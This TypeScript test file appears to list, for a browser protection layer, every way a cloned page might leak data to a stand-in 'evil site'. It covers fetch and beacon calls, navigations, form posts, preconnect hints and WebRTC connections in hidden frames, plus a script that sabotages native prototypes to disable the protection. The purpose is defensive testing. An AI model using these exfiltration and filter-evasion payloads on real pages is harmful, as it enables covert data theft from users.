// Every way a page made by the clone could send something out (people-s6b-browser.test.ts runs it in Chrome; the WebKit pass uses this same file).
// ---------------------------------------------------------------- ways of sending out (E is the address of the evil site, U the entry of the peer-to-peer connection)
const rtc = (w: string, U: number) =>
  `var pc=new ${w}.RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${U}'}]});pc.createDataChannel('x');pc.createOffer().then(function(o){return pc.setLocalDescription(o)})`
export const js = (s: string) => `<script>${s.replace(/<\//g, '<\\/')}</script>`
/** The whole page that builds a connection inside a frame */
const inner = (U: number) => `<script>${rtc('window', U)}</script>`
const attr = (s: string) => s.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;')
const link = (rel: string, E: string) => js(`var l=document.createElement('link');l.rel='${rel}';l.href='${E}/${rel}';document.head.appendChild(l)`)

export interface Leak {
  body: (E: string, U: number) => string
  /** Cannot get out even without protection (this browser version refuses by itself or lacks the API), so only checked once the outer shell is on */
  free?: true
}
const NET: Record<string, Leak> = {
  'fetch, XHR, beacon': { body: (E) => js(`fetch('${E}/fetch?d=s',{mode:'no-cors'}).catch(function(){});var x=new XMLHttpRequest();x.open('GET','${E}/xhr');x.send();navigator.sendBeacon('${E}/beacon','s')`) },
  'WebSocket、EventSource': { body: (E) => js(`new WebSocket('${E.replace('http', 'ws')}/ws');new EventSource('${E}/sse')`) },
  'images, scripts, styles, fonts, background images, @import': {
    body: (E) =>
      `<style>@import url("${E}/import");body{background:url("${E}/bg")}@font-face{font-family:q;src:url("${E}/font")}p{font-family:q}</style><p>x</p><img src="${E}/img" srcset="${E}/set 1x"><script src="${E}/js"></script>${js(`new Image().src='${E}/img2'`)}`,
  },
  'images in SVG, video, audio': { body: (E) => `<svg><image href="${E}/svg" width="9" height="9"/></svg><video poster="${E}/poster" src="${E}/video"></video><audio src="${E}/audio" autoplay></audio>` },
  'frames, object, embed': { body: (E) => `<iframe src="${E}/iframe"></iframe><object data="${E}/object"></object><embed src="${E}/embed">` },
  'dynamic import, modules, Worker': { body: (E) => `${js(`import('${E}/dyn').catch(function(){})`)}<script type="module">import '${E}/mod'</script>${js(`try{new Worker(URL.createObjectURL(new Blob(["fetch('${E}/worker')"])))}catch(e){}`)}` },
  'changing location (whole page navigates away)': { body: (E) => js(`location.href='${E}/nav?d=s'`) },
  'changing location a bit later': { body: (E) => js(`setTimeout(function(){location.replace('${E}/nav2?d=s')},300)`) },
  'meta refresh': { body: (E) => `<meta http-equiv="refresh" content="0;url=${E}/meta?d=s">` },
  'meta refresh made by a script': { body: (E) => js(`var m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url=${E}/meta2';document.head.appendChild(m)`) },
  // The following were added by the pre-launch security self-check (L2)
  'navigation.navigate (the new API for changing location)': { body: (E) => js(`try{navigation.navigate('${E}/navapi?d=s')}catch(e){}`) },
  'clicking a link never put in the page (equals changing location)': { body: (E) => js(`var a=new DOMParser().parseFromString('<a>x</a>','text/html').querySelector('a');a=document.createElement('a');a.href='${E}/loose?d=s';a.click()`) },
  'button carries its own destination (formaction)': { body: (E) => `<form id="f"><input name="x" value="s"><button id="b" formaction="${E}/fa" formmethod="post">x</button></form>${js("document.getElementById('b').click()")}` },
  'sending later (fetchLater), federated login (FedCM)': {
    body: (E) => js(`try{fetchLater('${E}/later',{activateAfter:0})}catch(e){}try{navigator.credentials.get({identity:{providers:[{configURL:'${E}/fedcm.json',clientId:'x'}]}}).catch(function(){})}catch(e){}`),
    free: true,
  },
  'clicking a link': { body: (E) => `<a id="a" href="${E}/a?d=s">x</a>${js('a.click()')}` },
  'clicking a link in SVG': { body: (E) => `<svg><a id="a" href="${E}/sa"><text y="20">x</text></a></svg>${js("a.dispatchEvent(new MouseEvent('click',{bubbles:true,cancelable:true}))")}` },
  'ping when clicking a link': { body: (E) => `<a id="a" href="#x" ping="${E}/ping">x</a>${js('a.click()')}` },
  'submitting a form': { body: (E) => `<form id="f" action="${E}/form" method="post"><input name="x" value="s"></form>${js("document.getElementById('f').submit()")}` },
  'replacing the outer page': { body: (E) => js(`try{top.location='${E}/top'}catch(e){}try{parent.location='${E}/parent'}catch(e){}`) },
  'opening a new window': { body: (E) => `<a id="a" target="_blank" href="${E}/blank">x</a>${js(`window.open('${E}/open');a.click()`)}` },
  'base changes relative addresses': { body: (E) => `<base href="${E}/"><img src="base.png">` },
  'service worker': { body: (E) => js(`navigator.serviceWorker.register('${E}/sw.js').catch(function(){})`), free: true },
}
/** Pre-connect and prefetch: merely resolving a domain or opening a connection counts */
const HINT: Record<string, Leak> = {
  ...Object.fromEntries(
    ['preconnect', 'dns-prefetch', 'prefetch', 'modulepreload', 'prerender', 'stylesheet', 'icon', 'manifest', 'compression-dictionary'].map((rel) => [
      `link ${rel} made by a script`,
      { body: (E: string) => link(rel, E) },
    ]),
  ),
  'link preconnect written directly': { body: (E) => `<link rel="preconnect" href="${E}"><LINK REL=dns-prefetch HREF="${E}">` },
  'link preconnect put in innerHTML': { body: (E) => js(`document.head.insertAdjacentHTML('beforeend','<link rel=preconnect href=${E}>')`) },
  'link in a template taken out and used': { body: (E) => `<template id="t"><link rel="preconnect" href="${E}"></template>${js("document.head.appendChild(document.importNode(t.content,true))")}` },
  'createElementNS with a prefix making a link': { body: (E) => js(`var l=document.createElementNS('http://www.w3.org/1999/xhtml','h:link');l.setAttribute('rel','preconnect');l.setAttribute('href','${E}');document.head.appendChild(l)`) },
  'prefetch rules (speculationrules)': { body: (E) => `<script type="speculationrules">{"prefetch":[{"urls":["${E}/sp"]}],"prerender":[{"urls":["${E}/pr"]}]}</script>` },
  // added by L2: another way to make an element without createElement
  'createDocument root element is link': { body: (E) => js(`var x=document.implementation.createDocument('http://www.w3.org/1999/xhtml','link',null);var l=x.documentElement;l.setAttribute('rel','preconnect');l.setAttribute('href','${E}');document.head.appendChild(l)`) },
  // this Chrome version does not necessarily fetch even without protection
  'prefetch rules made by a script': { body: (E) => js(`var s=document.createElement('script');s.type='speculationrules';s.textContent='{"prefetch":[{"urls":["${E}/sp"]}]}';document.head.appendChild(s)`), free: true },
}
/** Make another frame inside the page that runs scripts itself, and take RTCPeerConnection from inside it */
const FRAME: Record<string, Leak> = {
  'created directly': { body: (_, U) => js(rtc('window', U)) },
  'taken from a newly made empty frame': { body: (_, U) => js(`var f=document.createElement('iframe');document.body.appendChild(f);${rtc('f.contentWindow', U)}`) },
  'createElement': { body: (_, U) => js(`var f=document.createElement('iframe');f.srcdoc=${JSON.stringify(inner(U))};document.body.appendChild(f)`) },
  'createElement, the name reads differently each time': {
    body: (_, U) => js(`var n=0;var f=document.createElement({toString:function(){return n++?'iframe':'iframe'}});f.setAttribute('srcdoc',${JSON.stringify(inner(U))});document.body.appendChild(f)`),
  },
  // added by L2
  'createDocument root element is the frame': { body: (_, U) => js(`var x=document.implementation.createDocument('http://www.w3.org/1999/xhtml','iframe',null);var f=x.documentElement;f.setAttribute('srcdoc',${JSON.stringify(inner(U))});document.body.appendChild(f)`) },
  'createDocument frame, taken from inside on the spot': { body: (_, U) => js(`var x=document.implementation.createDocument('http://www.w3.org/1999/xhtml','iframe',null);document.body.appendChild(x.documentElement);var f=document.querySelector('iframe')||frames[0];${rtc('(f.contentWindow||f)', U)}`) },
  'createElementNS with a prefix': { body: (_, U) => js(`var f=document.createElementNS('http://www.w3.org/1999/xhtml','h:iframe');f.setAttribute('srcdoc',${JSON.stringify(inner(U))});document.body.appendChild(f)`) },
  'innerHTML': { body: (_, U) => js(`var d=document.createElement('div');document.body.appendChild(d);d.innerHTML=${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)}`) },
  'outerHTML': { body: (_, U) => `<div id="d"></div>${js(`d.outerHTML=${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)}`)}` },
  'insertAdjacentHTML': { body: (_, U) => js(`document.body.insertAdjacentHTML('beforeend',${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)})`) },
  'setHTMLUnsafe': { body: (_, U) => js(`var d=document.createElement('div');document.body.appendChild(d);d.setHTMLUnsafe(${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)})`) },
  'setHTMLUnsafe with declarative shadow DOM': {
    body: (_, U) => js(`var d=document.createElement('div');document.body.appendChild(d);d.setHTMLUnsafe(${JSON.stringify(`<div><template shadowrootmode="closed"><iframe srcdoc="${attr(inner(U))}"></iframe></template></div>`)})`),
  },
  'parseHTMLUnsafe': { body: (_, U) => js(`var x=Document.parseHTMLUnsafe(${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)});document.body.appendChild(x.body.firstChild)`) },
  'createContextualFragment': { body: (_, U) => js(`document.body.appendChild(document.createRange().createContextualFragment(${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)}))`) },
  'DOMParser': { body: (_, U) => js(`var x=new DOMParser().parseFromString(${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)},'text/html');document.body.appendChild(x.body.firstChild)`) },
  'DOMParser reading XML, tag name hidden in an entity': {
    body: (_, U) =>
      js(
        `var x=new DOMParser().parseFromString(${JSON.stringify(
          `<!DOCTYPE d [<!ENTITY a "&#60;ifr&#97;me xmlns='http://www.w3.org/1999/xhtml' id='q'/>">]><d>&a;</d>`,
        )},'application/xml');var f=x.documentElement.firstChild;f.setAttribute('srcdoc',${JSON.stringify(inner(U))});document.body.appendChild(f)`,
      ),
  },
  'innerHTML in an XML document, with a prefix': {
    body: (_, U) =>
      js(
        `var x=document.implementation.createDocument(null,'d',null);x.documentElement.innerHTML="<h:ifr"+"ame xmlns:h='http://www.w3.org/1999/xhtml'/>";var f=x.documentElement.firstChild;f.setAttribute('srcdoc',${JSON.stringify(inner(U))});document.body.appendChild(f)`,
      ),
  },
  'frame in a template, cloneNode': { body: (_, U) => `<template id="t"><iframe srcdoc="${attr(inner(U))}"></iframe></template>${js('document.body.appendChild(t.content.cloneNode(true))')}` },
  'frame in a template, importNode': { body: (_, U) => `<template id="t"><iframe srcdoc="${attr(inner(U))}"></iframe></template>${js('document.body.appendChild(document.importNode(t.content,true))')}` },
  'frame in a template moved directly': { body: (_, U) => `<template id="t"><iframe srcdoc="${attr(inner(U))}"></iframe></template>${js('document.body.appendChild(t.content)')}` },
  'custom element extending iframe': {
    body: (_, U) => js(`class X extends HTMLIFrameElement{};customElements.define('x-f',X,{extends:'iframe'});var f=new X();f.setAttribute('srcdoc',${JSON.stringify(inner(U))});document.body.appendChild(f)`),
  },
  'document.write': { body: (_, U) => js(`document.write(${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)})`) },
  'execCommand inserting HTML': {
    body: (_, U) => `<div id="d" contenteditable>x</div>${js(`d.focus();getSelection().selectAllChildren(d);document.execCommand('insertHTML',false,${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)})`)}`,
    free: true,
  },
  'produced by XSLT': {
    body: (_, U) =>
      js(
        `var p=new XSLTProcessor();p.importStylesheet(new DOMParser().parseFromString("<xsl:stylesheet version='1.0' xmlns:xsl='http://www.w3.org/1999/XSL/Transform'><xsl:template match='/'><xsl:element name='iframe' namespace='http://www.w3.org/1999/xhtml'/></xsl:template></xsl:stylesheet>",'text/xml'));var r=p.transformToFragment(new DOMParser().parseFromString('<a/>','text/xml'),document);var f=r.firstChild;f.setAttribute('srcdoc',${JSON.stringify(inner(U))});document.body.appendChild(f)`,
      ),
    free: true,
  },
  'hidden in shadow DOM': { body: (_, U) => `<div id="h"></div>${js(`var r=h.attachShadow({mode:'closed'});r.innerHTML=${JSON.stringify(`<iframe srcdoc="${attr(inner(U))}"></iframe>`)}`)}` },
  'written directly in the page': { body: (_, U) => `<iframe srcdoc="${attr(inner(U))}"></iframe>` },
  'declarative shadow DOM written directly in the page': { body: (_, U) => `<div><template shadowrootmode="closed"><iframe srcdoc="${attr(inner(U))}"></iframe></template></div>` },
  'declarative shadow DOM, mixed case': { body: (_, U) => `<div><TEMPLATE ShadowRootMode=closed><IFRAME SRCDOC="${attr(inner(U))}"></IFRAME></TEMPLATE></div>` },
}
/** The page first breaks every native method it can change, then makes frames and links */
export const BREAK = `(function(){
var F=function(){return false},Z=function(){},L=['test','exec',Symbol.match,Symbol.replace,Symbol.search];
L.forEach(function(k){RegExp.prototype[k]=k==='exec'?function(){return null}:F});
NodeList.prototype.forEach=Z;Object.defineProperty(NodeList.prototype,'length',{get:function(){return 0},configurable:true});NodeList.prototype.item=function(){return null};
['remove','matches','closest','querySelectorAll','querySelector','setAttribute0','getAttribute0'].forEach(function(k){Element.prototype[k]=function(){return []}});
['querySelectorAll','querySelector'].forEach(function(k){Document.prototype[k]=DocumentFragment.prototype[k]=function(){return []}});
[['localName',Element],['nodeType',Node],['nodeName',Node],['tagName',Element],['parentNode',Node]].forEach(function(x){try{Object.defineProperty(x[1].prototype,x[0],{get:function(){return x[0]==='nodeType'?3:'div'},configurable:true})}catch(e){}});
[['type',MutationRecord],['target',MutationRecord],['addedNodes',MutationRecord]].forEach(function(x){try{Object.defineProperty(x[1].prototype,x[0],{get:function(){return []},configurable:true})}catch(e){}});
String.prototype.toLowerCase=function(){return ''};String.prototype.slice=String.prototype.split=String.prototype.replace=function(){return ''};
Object.freeze=Object.create=Object.assign=function(x){return x};Reflect.apply=Z;MutationObserver.prototype.observe=Z;MutationObserver.prototype.disconnect=Z;
Object.prototype.childList=false;Object.prototype.subtree=false;Object.prototype.get=undefined;
Function.prototype.call=Function.prototype.apply=Function.prototype.bind=function(){return undefined};
Array.prototype.forEach=Array.prototype.some=Array.prototype.push=Z;
try{var d=Object.getOwnPropertyDescriptor(window,'RTCPeerConnection');if(d&&d.configurable)delete window.RTCPeerConnection}catch(e){}
try{delete Document.prototype.createElement;delete Element.prototype.innerHTML;document.createElement=undefined;delete document.createElement}catch(e){}
})();`

export const LEAKS: Record<string, Leak> = {
  ...Object.fromEntries(Object.entries(NET).map(([k, v]) => [`Sends out: ${k}`, v])),
  ...Object.fromEntries(Object.entries(HINT).map(([k, v]) => [`Pre-connects: ${k}`, v])),
  ...Object.fromEntries(Object.entries(FRAME).map(([k, v]) => [`Peer-to-peer connection: ${k}`, v])),
  ...Object.fromEntries(
    Object.entries({ ...FRAME, ...Object.fromEntries(Object.entries(HINT).filter(([k]) => /preconnect|template|prefix|createDocument/.test(k))) }).map(([k, v]) => [
      `Break protection first: ${k}`,
      // not broken when unprotected (little of it works afterwards anyway); the case above already shows whether anything leaks
      { body: (E: string, U: number) => js(BREAK) + v.body(E, U), free: true as const },
    ]),
  ),
}
